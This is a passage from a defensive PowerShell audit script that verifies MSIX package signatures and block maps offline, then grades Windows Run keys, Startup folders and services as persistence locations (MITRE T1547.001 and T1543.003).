                $h = Get-ImprintHasher $hashOid
                if ($null -eq $sig -or $null -eq $h) { $tsWhy = 'its timestamp names a hash, or covers a signature, this check cannot read'; break }
                try { $want = $h.ComputeHash($sig) } finally { $h.Dispose() }
                if ([Convert]::ToBase64String($want) -cne [Convert]::ToBase64String($hashed)) { $tsWhy = "its timestamp does not cover this package's signature"; break }
                $tr = ''; $tt = ''; $ti = [long]0
                $te = [DzChain]::Build($tok.SignerInfos[0].Certificate, $tok.Certificates, $roots, '1.3.6.1.5.5.7.3.8', $gen, [ref]$tr, [ref]$tt, [ref]$ti)
                if (-not (Test-ChainStatusOk $te) -or -not (Test-PinnedEnd $tt $ti)) { $tsWhy = ("its timestamp's signer does not chain, offline, to a pinned Microsoft root as a time-stamping authority (status {0}, ending at {1})" -f (Get-StatusText $te), $(if ($tr) { $tr } else { 'nothing' })); break }
                $at = $gen; $out.Stamped = $true
            } catch { $tsWhy = 'its timestamp could not be verified (' + (Get-OneLine $_.Exception.Message) + ')' }
            break
        }
        if (-not $out.Stamped) { $out.TsWhy = $tsWhy }
        $root = ''; $thumb = ''; $info = [long]0
        $err = [DzChain]::Build($leaf, $Cms.Certificates, $roots, '1.3.6.1.5.5.7.3.3', $at, [ref]$root, [ref]$thumb, [ref]$info)
        $out.Root = $root; $out.RootThumb = $thumb
        if ($at -gt 0) { $out.At = [DateTime]::FromFileTimeUtc($at).ToString('yyyy-MM-dd HH:mm:ss') + ' UTC (its verified timestamp)' } else { $out.At = 'now' }
        if ($err -lt 0) { $out.Why = 'Windows built no chain for its signer'; return $out }
        $out.Status = Get-StatusText $err
        # The engine was given only the pinned roots; the chain must ALSO be
        # seen to end at one of them, and not by peer trust -- a promise
        # about an engine is checked, not taken.
        if ((Test-ChainStatusOk $err) -and -not (Test-PinnedEnd $thumb $info)) { $out.Why = "its signer's chain ends at $(if ($root) { $root } else { 'nothing' }), not at a pinned Microsoft root"; return $out }
        if (-not (Test-ChainStatusOk $err)) {
            if ($err -eq 1 -and -not $out.Stamped) { $out.Why = "its signer's certificate has expired and $tsWhy (status $($out.Status))" }
            else { $out.Why = "its signer does not chain, offline, to a pinned Microsoft root as a code signer, as at $($out.At) (status $($out.Status))" }
            return $out
        }
        $out.Ok = $true
        return $out
    } catch { $out.Why = 'the chain could not be checked (' + (Get-OneLine $_.Exception.Message) + ')'; return $out }
}
$script:MaxBlockMapBytes = 268435456
function Test-BlockMapFile {
    param([string]$BlockMap, [string]$Rel, [string]$File, [string]$Signature = '', [string]$Publisher = '')
    $doc = New-Object System.Xml.XmlDocument
    try {
        $set = New-Object System.Xml.XmlReaderSettings
        $set.DtdProcessing = [System.Xml.DtdProcessing]::Prohibit
        $set.XmlResolver = $null
        $doc.XmlResolver = $null
        $rd = [System.Xml.XmlReader]::Create($BlockMap, $set)
        try { $doc.Load($rd) } finally { $rd.Close() }
    } catch { return 'unread' }
    # The package's hash, named by the block map (SHA-256, -384 or -512).
    $hm = [string]$doc.DocumentElement.GetAttribute('HashMethod')
    $alg = ''; $hlen = 0
    if ($hm -ceq 'http://www.w3.org/2001/04/xmlenc#sha256') { $alg = 'SHA256'; $hlen = 32 }
    elseif ($hm -ceq 'http://www.w3.org/2001/04/xmldsig-more#sha384') { $alg = 'SHA384'; $hlen = 48 }
    elseif ($hm -ceq 'http://www.w3.org/2001/04/xmlenc#sha512') { $alg = 'SHA512'; $hlen = 64 }
    else { return 'unread' }
    # The block map is itself vouched for by the package's signature file:
    # AppxSignature.p7x (a 'PKCX' header, then PKCS #7) signs content that
    # begins 'APPX' and then holds 4-byte tags each followed by a digest
    # (AXPC, AXCD, AXCT, AXBM, AXCI); AXBM's is the block map's. Checked
    # offline: the signature over that content, the signer's certificate chained offline to
    # a root this machine trusts (Test-PackageChain), and the signer's name
    # against the package's publisher, compared as names. Skipped only when no
    # signature path is given (CI's reader test of a copied map).
    if ($Signature.Length -gt 0) {
        try {
            Add-Type -AssemblyName System.Security -ErrorAction SilentlyContinue
            $sb = [IO.File]::ReadAllBytes($Signature)
            if ($sb.Length -lt 8 -or [Text.Encoding]::ASCII.GetString($sb, 0, 4) -cne 'PKCX') { return 'nosig' }
            $body = New-Object byte[] ($sb.Length - 4)
            [Array]::Copy($sb, 4, $body, 0, $body.Length)
            $cms = New-Object System.Security.Cryptography.Pkcs.SignedCms
            $cms.Decode($body)
            $cms.CheckSignature($true)
            $cert = $cms.SignerInfos[0].Certificate
            if ($null -eq $cert) { return 'nosig' }
            # The signer's certificate must chain, offline, to a root this
            # machine trusts: a name proves nothing, since anyone can make a
            # certificate naming the publisher.
            $chain = Test-PackageChain $cms $body
            $script:lastChainWhy = [string]$chain.Why
            if (-not $chain.Ok) { return 'nochain' }
            $same = [string]::Equals([string]$cert.Subject, $Publisher, [StringComparison]::Ordinal)
            if (-not $same) {
                try { $same = [string]::Equals((New-Object System.Security.Cryptography.X509Certificates.X500DistinguishedName($Publisher)).Format($false), $cert.SubjectName.Format($false), [StringComparison]::Ordinal) } catch { $same = $false }
            }
            if (-not $same) { return 'nosig' }
            $ct = $cms.ContentInfo.Content
            $magic = -1
            for ($i = 0; $i -le $ct.Length - 4; $i++) { if ($ct[$i] -eq 0x41 -and $ct[$i + 1] -eq 0x50 -and $ct[$i + 2] -eq 0x50 -and $ct[$i + 3] -eq 0x58) { $magic = $i; break } }
            if ($magic -lt 0) { return 'nosig' }
            $at = -1; $pos = $magic + 4
            while ($pos + 4 + $hlen -le $ct.Length) {
                $t = [Text.Encoding]::ASCII.GetString($ct, $pos, 4)
                if ($t -cnotmatch '^AX[A-Z]{2}\z') { break }
                if ($t -ceq 'AXBM') { $at = $pos + 4; break }
                $pos += 4 + $hlen
            }
            if ($at -lt 0) { return 'nosig' }
            $hasher = [System.Security.Cryptography.HashAlgorithm]::Create($alg)
            try { $hb = $hasher.ComputeHash([IO.File]::ReadAllBytes($BlockMap)) } finally { $hasher.Dispose() }
            for ($i = 0; $i -lt $hlen; $i++) { if ($hb[$i] -ne $ct[$at + $i]) { return 'nosig' } }
        } catch { return 'nosig' }
    }
    $node = $null
    foreach ($fe in @($doc.DocumentElement.ChildNodes)) {
        if ($fe.NodeType -ne [System.Xml.XmlNodeType]::Element -or $fe.LocalName -cne 'File') { continue }
        if ([string]::Equals([string]$fe.GetAttribute('Name'), $Rel, [StringComparison]::OrdinalIgnoreCase)) { $node = $fe; break }
    }
    if ($null -eq $node) { return 'notlisted' }
    $size = [long]-1
    if (-not [long]::TryParse([string]$node.GetAttribute('Size'), [ref]$size) -or $size -lt 0 -or $size -gt $script:MaxBlockMapBytes) { return 'unread' }
    $fs = $null; $sha = $null
    try {
        $fs = [IO.File]::Open($File, [IO.FileMode]::Open, [IO.FileAccess]::Read, [IO.FileShare]::Read)
        if ([long]$fs.Length -ne $size) { return 'nomatch' }
        $sha = [System.Security.Cryptography.HashAlgorithm]::Create($alg)
        $buf = New-Object byte[] 65536
        foreach ($b in @($node.ChildNodes)) {
            if ($b.NodeType -ne [System.Xml.XmlNodeType]::Element -or $b.LocalName -cne 'Block') { continue }
            $got = 0
            while ($got -lt 65536) { $r = $fs.Read($buf, $got, 65536 - $got); if ($r -le 0) { break }; $got += $r }
            if ($got -eq 0) { return 'nomatch' }
            if (-not [string]::Equals([Convert]::ToBase64String($sha.ComputeHash($buf, 0, $got)), [string]$b.GetAttribute('Hash'), [StringComparison]::Ordinal)) { return 'nomatch' }
        }
        if ($fs.Position -ne $fs.Length) { return 'nomatch' }
        return 'match'
    } catch { return 'unread' }
    finally {
        if ($fs) { $fs.Dispose() }
        if ($sha) { $sha.Dispose() }
    }
}
# The MSIX package a service program lives in: Windows signs the package,
# not each file inside it, so the file itself reads NotSigned (a field false
# positive, 2026-09-06: Intel's graphics service). Microsoft: "Any value other
# than None indicates that the package is signed with a trusted certificate,
# since it is not possible to install a package that is signed with an
# untrusted or otherwise invalid certificate." Asked once for every package
# (-AllUsers needs an administrator; the per-user list is the fallback).
$script:appxKinds = $null
function Get-MsixKind {
    param([string]$Full)
    if ($null -eq $script:appxKinds) {
        $script:appxKinds = New-Object 'System.Collections.Generic.Dictionary[string,string]' ([StringComparer]::Ordinal)
        $pk = @()
        try { $pk = @(Get-AppxPackage -AllUsers -ErrorAction Stop) } catch { try { $pk = @(Get-AppxPackage -ErrorAction Stop) } catch { $pk = @() } }
        foreach ($a in $pk) { if ($a -and $a.PackageFullName) { $script:appxKinds[[string]$a.PackageFullName] = ([string]$a.SignatureKind + '|' + [string]$a.Publisher) } }
    }
    if ($script:appxKinds.ContainsKey($Full)) {
        $v = [string]$script:appxKinds[$Full]; $bar = $v.IndexOf('|')
        return @{ Resolved = $true; Kind = $v.Substring(0, $bar); Publisher = $v.Substring($bar + 1) }
    }
    return @{ Resolved = $false; Kind = ''; Publisher = '' }
}
# The facts a service's program is graded on: the shared reader's, and two
# rules carried over from the old service check. (1) A certificate past its
# end date with no timestamp is not a valid signature. (Revocation is what
# Windows' own signature answer already says: a certificate it distrusts is
# not 'Valid'. A check that asks the issuer would make a network connection,
# which -readonly promises this audit never does.) (2) A NotSigned program
# inside %ProgramFiles%\WindowsApps is graded by its package: Store or System
# is a signed vendor; Developer, Enterprise and None are named; a package
# that cannot be looked up is named, or, on a standard-user token, deferred.
$script:svcFacts = New-Object 'System.Collections.Generic.Dictionary[string,object]' ([StringComparer]::Ordinal)
function Get-ServiceImageFacts {
    param([string]$Path)
    if ($script:svcFacts.ContainsKey($Path)) { return $script:svcFacts[$Path] }
    $f0 = Get-ImageFacts $Path
    $f = @{}
    if ($f0 -is [hashtable]) { foreach ($kk in @($f0.Keys)) { $f[$kk] = $f0[$kk] } }
    $real = [string]$f.RealPath
    if ($real.Length -eq 0) { $real = $Path }
    if ([string]$f.State -ceq 'signed' -and $f.NotAfter -is [datetime] -and $f.NotAfter -lt (Get-Date) -and -not [bool]$f.Stamped) {
        $f.State = 'unsigned'
        $f.Status = "its signing certificate ended on $($f.NotAfter.ToString('yyyy-MM-dd')) and the signature carries no timestamp"
    }
    $pf = ''
    if ($script:machineEnv -is [hashtable]) { $pf = [string]$script:machineEnv['programfiles'] }
    if ($pf.Length -eq 0) { $pf = [string]$env:ProgramW6432 }
    if ($pf.Length -eq 0) { $pf = [string]$env:ProgramFiles }
    $apps = Get-AsciiFold ((Get-NormalWinPath (Join-WinPath $pf 'WindowsApps')) + '\')
    if ([string]$f.State -ceq 'unsigned' -and [string]$f.Status -ceq 'NotSigned' -and $pf.Length -gt 0 -and (Test-Starts (Get-AsciiFold (Get-NormalWinPath $real)) $apps)) {
        $after = (Get-NormalWinPath $real).Substring($apps.Length)
        $cut = Get-IndexOf $after '\'
        if ($cut -gt 0) {
            $full = $after.Substring(0, $cut)
            $mk = Get-MsixKind $full
            if ($mk.Resolved -and ($mk.Kind -ceq 'Store' -or $mk.Kind -ceq 'System')) {
                # The package's signature covers its own files only: this one
                # must be on its block map, every block matching.
                $root = (Get-NormalWinPath $real).Substring(0, $apps.Length + $cut)
                # Both files through the door first: a link there could lead
                # to a server, and reading it would connect to that server.
                $bmPath = Join-WinPath $root 'AppxBlockMap.xml'; $sgPath = Join-WinPath $root 'AppxSignature.p7x'
                $bmv = 'unread'
                $bf = Get-FileFacts $bmPath $probeLive $driveKindLive; $sf = Get-FileFacts $sgPath $probeLive $driveKindLive
                if ((Test-InList ([string]$bf.State) @('signed', 'unsigned', 'unverified')) -and (Test-InList ([string]$sf.State) @('signed', 'unsigned', 'unverified'))) {
                    $bmv = Test-BlockMapFile (Get-OpenPath $bmPath) $after.Substring($cut + 1) (Get-OpenPath $real) (Get-OpenPath $sgPath) ([string]$mk.Publisher)
                } elseif ((Test-Same ([string]$sf.State) 'absent')) { $bmv = 'nosig' }
                if ($bmv -ceq 'match') {
                    $f = @{ State = 'signed'; CN = "MSIX package $full, signed ($($mk.Kind))"; RealPath = $real; OriginalName = ''; ProductName = ''; OsBinary = $false }
                } elseif ($bmv -ceq 'unread' -and -not $script:tokenElevated) {
                    $f = @{ State = 'unverified'; Why = "its MSIX package's block map ($full) is not one this standard-user token can read"; Defer = $true; RealPath = $real }
                } else {
                    $why = 'whose block map does not list this file'
                    if ($bmv -ceq 'nomatch') { $why = 'whose block map lists this file with other contents' }
                    if ($bmv -ceq 'unread') { $why = 'whose block map could not be read (or is larger than this check reads)' }
                    if ($bmv -ceq 'nosig') { $why = 'whose block map is not the one the package''s own signature file vouches for' }
                    if ($bmv -ceq 'nochain') { $why = "whose signature file's certificate does not chain, offline, to a root this machine trusts ($([string]$script:lastChainWhy))" }
                    $f.Status = "it is in MSIX package $full ($($mk.Kind)-signed), $why -- the package's signature does not cover it"
                }
            } elseif ($mk.Resolved -and $mk.Kind -ceq 'None') {
                $f.Status = "it is in MSIX package $full, which is not signed"
            } elseif ($mk.Resolved) {
                $f.Status = "it is in MSIX package $full, signed $($mk.Kind) -- not vetted by the Store"
            } elseif (-not $script:tokenElevated) {
                $f = @{ State = 'unverified'; Why = "its MSIX package ($full) is not one this standard-user token can look up"; Defer = $true; RealPath = $real }
            } else {
                $f.Status = "it is in MSIX package $full, which Windows did not list"
            }
        }
    }
    $script:svcFacts[$Path] = $f
    return $f
}

# ---- Run and RunOnce (-Part Run) (T1547.001) -----------------------------
if ($Part -eq 'Run') {
    '--- [T1547.001] Run and RunOnce: commands Windows starts at sign-in ---'
    $runSpec = @()
    if ($CiRunKeys.Count) {
        foreach ($ck in $CiRunKeys) {
            $hv = 'HKCU'; if ($ck -cmatch '^HKLM:\\') { $hv = 'HKLM' }
            $runSpec += ,@{ Hive = $hv; Sub = ($ck -replace '^HK(CU|LM):\\', ''); Once = ($ck -match 'RunOnce$') }
        }
    } else {
        $runSpec += ,@{ Hive = 'HKCU'; Sub = 'Software\Microsoft\Windows\CurrentVersion\Run'; Once = $false }
        $runSpec += ,@{ Hive = 'HKCU'; Sub = 'Software\Microsoft\Windows\CurrentVersion\RunOnce'; Once = $true }
        $runSpec += ,@{ Hive = 'HKLM'; Sub = 'Software\Microsoft\Windows\CurrentVersion\Run'; Once = $false }
        $runSpec += ,@{ Hive = 'HKLM'; Sub = 'Software\Microsoft\Windows\CurrentVersion\RunOnce'; Once = $true }
        $runSpec += ,@{ Hive = 'HKCU'; Sub = 'Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run'; Once = $false }
        $runSpec += ,@{ Hive = 'HKLM'; Sub = 'Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run'; Once = $false }
        $runSpec += ,@{ Hive = 'HKLM'; Sub = 'Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunOnce'; Once = $true }
        # Group Policy's "Run these programs at user logon": the same format,
        # honoured by Explorer the same way (MITRE T1547.001).
        $runSpec += ,@{ Hive = 'HKCU'; Sub = 'Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run'; Once = $false }
        $runSpec += ,@{ Hive = 'HKLM'; Sub = 'Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run'; Once = $false }
    }
    # HKLM through its 64-bit view, so a 32-bit host still reads the native
    # key (and Wow6432Node by its own name), not a redirected copy.
    $hklm64 = [Microsoft.Win32.Registry]::LocalMachine
    try { $hklm64 = [Microsoft.Win32.RegistryKey]::OpenBaseKey([Microsoft.Win32.RegistryHive]::LocalMachine, [Microsoft.Win32.RegistryView]::Registry64) } catch { $hklm64 = [Microsoft.Win32.Registry]::LocalMachine }
    $runKeysRead = @()
    foreach ($rs in $runSpec) {
        $base = [Microsoft.Win32.Registry]::CurrentUser
        if ($rs.Hive -ceq 'HKLM') { $base = $hklm64 }
        $rv = Read-RunValues -Base $base -SubPath ([string]$rs.Sub)
        $vs = @(foreach ($one in @($rv.Values)) { @{ Name = [string]$one.Name; Raw = [string]$one.Raw; Kind = [string]$one.Kind } })
        $runKeysRead += ,@{ Key = ([string]$rs.Hive + '\' + [string]$rs.Sub); Hive = [string]$rs.Hive; Once = [bool]$rs.Once; State = [string]$rv.State; Error = [string]$rv.Error; Values = $vs }
    }
    $run = $null; $fault = ''
    $ownRun = @()
    if ($OwnResumeWritten -ceq '1' -and $OwnResumeName.Length -gt 0 -and $OwnResumePath.Length -gt 0) {
        $q = '"' + $OwnResumePath + '"'
        $ownRun = @(@{ Hive = 'HKCU'; Once = $true; Name = $OwnResumeName; Raws = @(($q + ' -resume'), ($q + ' -resume -noAdmin')) })
    }
    try { $run = Get-RunReport -Keys $runKeysRead -Probe $probeLive -DriveKind $driveKindLive -Which $whichLive -SystemRoot $sysRoot -SystemDrive $sysDrive -ProfileRoot ([string]$env:USERPROFILE) -Elevated $script:tokenElevated -Own $ownRun }
    catch { $run = $null; $fault = Get-OneLine ([string]$_.Exception.Message) }
    if (-not ($run -is [hashtable])) {
        $run = @{ Lines = @("[WARNING] Run-key check NOT performed -- this check failed before it could grade the values ($(Get-CleanText $fault)) (T1547.001)."); Sev = 'OK'; Gap = 'WARNING'; Deferred = 0; Hits = @() }
    }
    $runGap = [string]$run.Gap
    $runDeferred = [int]$run.Deferred
    $runLines = @($run.Lines)
    $runExtra = New-Object System.Collections.Generic.List[string]
    if ($script:pathSkipped.Count) {
        $runExtra.Add("[WARNING] Run-key check NOT performed for $($script:pathSkipped.Count) folder(s) on this account's search path: $(Get-CleanText ((@($script:pathSkipped.ToArray()) | Select-Object -First 8) -join '; ')) -- each is reached through a link, is not on a local fixed drive, or could not be read, so this audit did not look inside. Windows would look there for a program that a Run value names without its folder ($(Get-CleanText ((@($script:namesAsked.ToArray()) | Select-Object -First 8) -join ', '))) (T1547.001).")
        $runGap = 'WARNING'
    }
    if ($script:budgetHit) {
        $runExtra.Add("[WARNING] Run-key check NOT performed in full -- this check had looked at $($script:MaxLooks) files and stopped; the values it could not finish are named above as not read (T1547.001).")
        $runGap = 'WARNING'
    }
    if ($script:pathDeferred.Count) {
        $runExtra.Add("[DEFERRED - ADMIN REQUIRED] Run keys: $($script:pathDeferred.Count) folder(s) on this account's search path could not be read from this standard-user token: $(Get-CleanText ((@($script:pathDeferred.ToArray()) | Select-Object -First 8) -join '; ')). An audit run as administrator reads them.")
        $runDeferred++
    }
    # The closing all-clear would be said over an incomplete search: dropped.
    if ($runExtra.Count) { $runLines = @($runLines | Where-Object { $_ -cnotmatch '^\[OK\] Run keys: \d+ command\(s\) graded, none raised' -and $_ -cnotmatch '^\[INFO\] Run keys: no Run or RunOnce command was found' }) }
    $runLines
    $runExtra.ToArray()
    if ($run.Sev -ne 'OK') {
        Write-WhenCaveat
        foreach ($h in @($run.Hits)) {
            $fp = ''
            if ($h.File) { $fp = Get-OpenPath ([string]$h.File) }
            # A 32-bit PowerShell is shown HKLM's Wow6432Node key under the
            # native key's name: that key's time is not printed (Get-KeyWhen).
            $kp = (([string]$h.Key) -replace '^(HKCU|HKLM)\\', '$1:\')
            if ($script:wow64 -and ([string]$h.Key) -cmatch '^HKLM\\') { $kp = '' }
            $w = Get-WhenLine -KeyPath $kp -FilePath $fp
            if ($w) { "  $(Get-CleanText ([string]$h.Key + '\' + [string]$h.Name))" + $w.Substring(1) }
        }
    }
    if (-not (Write-Marker -Name 'cmdline_run' -Sev $run.Sev)) { $wrote = $false }
    if (-not (Write-Marker -Name 'cmdline_run_gap' -Sev $runGap)) { $wrote = $false }
    if ($runDeferred -gt 0) { if (-not (Write-Marker -Name 'cmdline_run_deferred' -Sev ([string]$runDeferred))) { $wrote = $false } }
    if ($wrote) { [void](Write-Marker -Name 'cmdline_run_done' -Sev 'done') }
    else { "[INFO] A marker file could not be written to $(Get-CleanText $MarkerDir): the audit records the Run-key check as having produced no verdict." }
    exit 0
}

# ---- Startup folders (-Part Startup) (T1547.001) -------------------------
if ($Part -eq 'Startup') {
    # A 32-bit PowerShell on a 64-bit Windows is shown shortcuts through the
    # 32-bit shell, which reads a target stored under Program Files as the x86
    # folder: the 64-bit PowerShell runs this part instead, with the same
    # arguments, writing the same markers.
    if ($script:wow64) {
        # (A trailing backslash before the closing quote would escape it on
        # the child's command line.)
        $fwd = @('-Part', 'Startup', '-MarkerDir', $MarkerDir.TrimEnd('\'))
        if ($CiStartupUser.Length -gt 0) { $fwd += @('-CiStartupUser', $CiStartupUser) }
        if ($CiStartupCommon.Length -gt 0) { $fwd += @('-CiStartupCommon', $CiStartupCommon) }
        if ($Elevated -ge 0) { $fwd += @('-Elevated', [string]$Elevated) }
        Invoke-NativeStartupPart $PSCommandPath $fwd
    }
    '--- [T1547.001] Startup folders: what Windows starts at sign-in from them ---'
    $sfSpec = @()
    if ($CiStartupUser.Length -gt 0 -or $CiStartupCommon.Length -gt 0) {
        if ($CiStartupUser.Length -gt 0) { $sfSpec += ,@{ Scope = 'user'; Path = $CiStartupUser } }
        if ($CiStartupCommon.Length -gt 0) { $sfSpec += ,@{ Scope = 'common'; Path = $CiStartupCommon } }
    } else {
        # DoNotVerify: the path is named without Windows checking that it
        # exists (which would reach a redirected folder over the network);
        # Get-FileFacts decides below. And where Windows is told to keep each
        # folder (User Shell Folders, a T1547.001 location in its own right):
        # a value that is not the default is named by the report.
        $hklmSf = [Microsoft.Win32.Registry]::LocalMachine
        try { $hklmSf = [Microsoft.Win32.RegistryKey]::OpenBaseKey([Microsoft.Win32.RegistryHive]::LocalMachine, [Microsoft.Win32.RegistryView]::Registry64) } catch { $hklmSf = [Microsoft.Win32.Registry]::LocalMachine }
        foreach ($pair in @(@('user', 'Startup', 'Startup'), @('common', 'CommonStartup', 'Common Startup'))) {
            $pth = ''
            try { $pth = [string][Environment]::GetFolderPath([Environment+SpecialFolder]([string]$pair[1]), [Environment+SpecialFolderOption]::DoNotVerify) } catch { $pth = '' }
            $sfBase = [Microsoft.Win32.Registry]::CurrentUser
            if ([string]$pair[0] -ceq 'common') { $sfBase = $hklmSf }
            $sfSpec += ,@{ Scope = [string]$pair[0]; Path = $pth; Shell = (Read-ShellFolderValue $sfBase ([string]$pair[2])) }
        }
    }
    $sfRead = @()
    foreach ($sp in $sfSpec) {
        $pth = [string]$sp.Path
        if ($pth.Length -eq 0) { $sfRead += ,@{ Path = ('(the ' + [string]$sp.Scope + ' Startup folder)'); Scope = [string]$sp.Scope; State = 'unreadable'; Error = 'Windows did not name the folder'; Items = @() }; continue }
        # Opened only when it is a plain folder on a local fixed drive: a
        # redirected Start Menu on a server, or a folder reached through a
        # link, is named, never contacted.
        $ff = Get-FileFacts $pth $probeLive $driveKindLive
        $fs = [string]$ff.State
        if ($fs -ceq 'dir') {
            $rd = $null
            try { $rd = Read-StartupItems $pth } catch { $rd = @{ State = 'unreadable'; Error = (Get-OneLine ([string]$_.Exception.Message)); Items = @(); More = $false } }
            $sfRead += ,@{ Path = $pth; Scope = [string]$sp.Scope; State = [string]$rd.State; Error = [string]$rd.Error; Items = @($rd.Items); More = [bool]$rd.More; Shell = [string]$sp.Shell }
        } elseif ($fs -ceq 'absent') {
            $sfRead += ,@{ Path = $pth; Scope = [string]$sp.Scope; State = 'nokey'; Error = ''; Items = @(); Shell = [string]$sp.Shell }
        } elseif ($fs -ceq 'notlocal' -or $fs -ceq 'reparse') {
            $sfRead += ,@{ Path = $pth; Scope = [string]$sp.Scope; State = $fs; Error = ''; Items = @(); Shell = [string]$sp.Shell }
        } elseif ($fs -ceq 'unread') {
            $st = 'unreadable'; if ([bool]$ff.Denied) { $st = 'denied' }
            $sfRead += ,@{ Path = $pth; Scope = [string]$sp.Scope; State = $st; Error = [string]$ff.Why; Items = @() }
        } else {
            $sfRead += ,@{ Path = $pth; Scope = [string]$sp.Scope; State = 'unreadable'; Error = ('it is not a folder (' + $fs + ')'); Items = @() }
        }
    }
    $su = $null; $fault = ''
    try { $su = Get-StartupReport -Folders $sfRead -Probe $probeLive -DriveKind $driveKindLive -Which $whichLive -SystemRoot $sysRoot -SystemDrive $sysDrive -ProfileRoot ([string]$env:USERPROFILE) -Elevated $script:tokenElevated }
    catch { $su = $null; $fault = Get-OneLine ([string]$_.Exception.Message) }
    if (-not ($su -is [hashtable])) {
        $su = @{ Lines = @("[WARNING] Startup folder check NOT performed -- this check failed before it could grade the items ($(Get-CleanText $fault)) (T1547.001)."); Sev = 'OK'; Gap = 'WARNING'; Deferred = 0; Hits = @() }
    }
    $suGap = [string]$su.Gap
    $suDeferred = [int]$su.Deferred
    $suLines = @($su.Lines)
    $suExtra = New-Object System.Collections.Generic.List[string]
    if ($script:pathSkipped.Count) {
        $suExtra.Add("[WARNING] Startup folder check NOT performed for $($script:pathSkipped.Count) folder(s) on this account's search path: $(Get-CleanText ((@($script:pathSkipped.ToArray()) | Select-Object -First 8) -join '; ')) -- each is reached through a link, is not on a local fixed drive, or could not be read, so this audit did not look inside. Windows would look there for a program that a shortcut names without its folder ($(Get-CleanText ((@($script:namesAsked.ToArray()) | Select-Object -First 8) -join ', '))) (T1547.001).")
        $suGap = 'WARNING'
    }
    if ($script:budgetHit) {
        $suExtra.Add("[WARNING] Startup folder check NOT performed in full -- this check had looked at $($script:MaxLooks) files and stopped; the items it could not finish are named above as not read (T1547.001).")
        $suGap = 'WARNING'
    }
    if ($script:pathDeferred.Count) {
        $suExtra.Add("[DEFERRED - ADMIN REQUIRED] Startup folders: $($script:pathDeferred.Count) folder(s) on this account's search path could not be read from this standard-user token: $(Get-CleanText ((@($script:pathDeferred.ToArray()) | Select-Object -First 8) -join '; ')). An audit run as administrator reads them.")
        $suDeferred++
    }
    # The closing all-clear would be said over an incomplete search: dropped.
    if ($suExtra.Count) { $suLines = @($suLines | Where-Object { $_ -cnotmatch '^\[OK\] Startup folders: \d+ item\(s\) graded, none raised' -and $_ -cnotmatch '^\[INFO\] Startup folders: no item was found' }) }
    $suLines
    $suExtra.ToArray()
    if ($su.Sev -ne 'OK') {
        Write-WhenCaveat
        foreach ($h in @($su.Hits)) {
            # When the ITEM was placed in the folder: the shortcut's own file
            # times, or the placed program's.
            $fp = ''
            if ($h.Item) { $fp = Get-OpenPath ([string]$h.Item) }
            $w = Get-WhenLine -KeyPath '' -FilePath $fp
            if ($w) { "  $(Get-CleanText ([string]$h.Folder + '\' + [string]$h.Name))" + $w.Substring(1) }
        }
    }
    if (-not (Write-Marker -Name 'cmdline_startup' -Sev $su.Sev)) { $wrote = $false }
    if (-not (Write-Marker -Name 'cmdline_startup_gap' -Sev $suGap)) { $wrote = $false }
    if ($suDeferred -gt 0) { if (-not (Write-Marker -Name 'cmdline_startup_deferred' -Sev ([string]$suDeferred))) { $wrote = $false } }
    if ($wrote) { [void](Write-Marker -Name 'cmdline_startup_done' -Sev 'done') }
    else { "[INFO] A marker file could not be written to $(Get-CleanText $MarkerDir): the audit records the Startup folder check as having produced no verdict." }
    exit 0
}

# ---- Services (-Part Service) (T1543.003) ---------------------------------
if ($Part -eq 'Service') {
    '--- [T1543.003] Services: what Windows starts as a service, and the DLL its service hosts load ---'
    $probeSvc = { param([string]$p) Get-ServiceImageFacts $p }
    $svSpec = 'HKLM:\SYSTEM\CurrentControlSet\Services'
    if ($CiServicesKey.Length -gt 0) { $svSpec = $CiServicesKey }
    $rd = Read-ServiceEntries -Spec $svSpec
    $grp = $null
    if ($CiSvchostKey.Length -gt 0) { $grp = Read-SvchostGroups -Spec $CiSvchostKey } else { $grp = Read-SvchostGroups }
    $me = Read-MachineEnvironment
    $script:machineEnv = $me.Vars
    if ($CiMachinePath.Length -gt 0) { $script:machineEnv['path'] = $CiMachinePath }
    $svRoot = [string]$script:machineEnv['systemroot']
    if ($svRoot.Length -lt 3) { $svRoot = $sysRoot }
    $svDrive = $svRoot.Substring(0, 2)
    $script:searchDirs = @(Get-SearchDirs -PathText ([string](Expand-WithTable ([string]$script:machineEnv['path']) $script:machineEnv).Text) -Root $svRoot)
    $svc = $null; $fault = ''
    if ($rd.State -ceq 'ok') {
        $gRead = $null -ne $grp
        if (-not $gRead) { $grp = @{} }
        try { $svc = Get-ServiceReport -Services @($rd.Entries) -Groups $grp -GroupsRead $gRead -Probe $probeSvc -DriveKind $driveKindLive -Which $whichLive -SystemRoot $svRoot -SystemDrive $svDrive -Elevated $script:tokenElevated -MachineEnv $script:machineEnv }
        catch { $svc = $null; $fault = Get-OneLine ([string]$_.Exception.Message) }
    } else { $fault = "the Services key could not be read: $([string]$rd.Error)" }
    if (-not ($svc -is [hashtable])) {
        $svc = @{ Lines = @("[WARNING] Service check NOT performed -- this check failed before it could grade the services ($(Get-CleanText $fault)) (T1543.003)."); Sev = 'OK'; Gap = 'WARNING'; Deferred = 0; Hits = @() }
    }
    $svGap = [string]$svc.Gap
    $svDeferred = [int]$svc.Deferred
    $svLines = @($svc.Lines)
    $svExtra = New-Object System.Collections.Generic.List[string]
    if ([int]$rd.More -gt 0) {
        $svExtra.Add("[WARNING] Service check NOT performed for $([int]$rd.More) service key(s) -- the Services key holds more than any Windows ($($script:MaxServiceKeys)), and this check stopped there (T1543.003).")
        $svGap = 'WARNING'
    }
    if ($script:pathSkipped.Count) {
        $svExtra.Add("[WARNING] Service check NOT performed for $($script:pathSkipped.Count) folder(s) on this account's search path: $(Get-CleanText ((@($script:pathSkipped.ToArray()) | Select-Object -First 8) -join '; ')) -- a service that names its program without a folder ($(Get-CleanText ((@($script:namesAsked.ToArray()) | Select-Object -First 8) -join ', '))) would be looked for there (T1543.003).")
        $svGap = 'WARNING'
    }
    if ($script:budgetHit) {
        $svExtra.Add("[WARNING] Service check NOT performed in full -- this check had looked at $($script:MaxLooks) files and stopped; the services it could not finish are named above as not read (T1543.003).")
        $svGap = 'WARNING'
    }
    if ($script:pathDeferred.Count) {
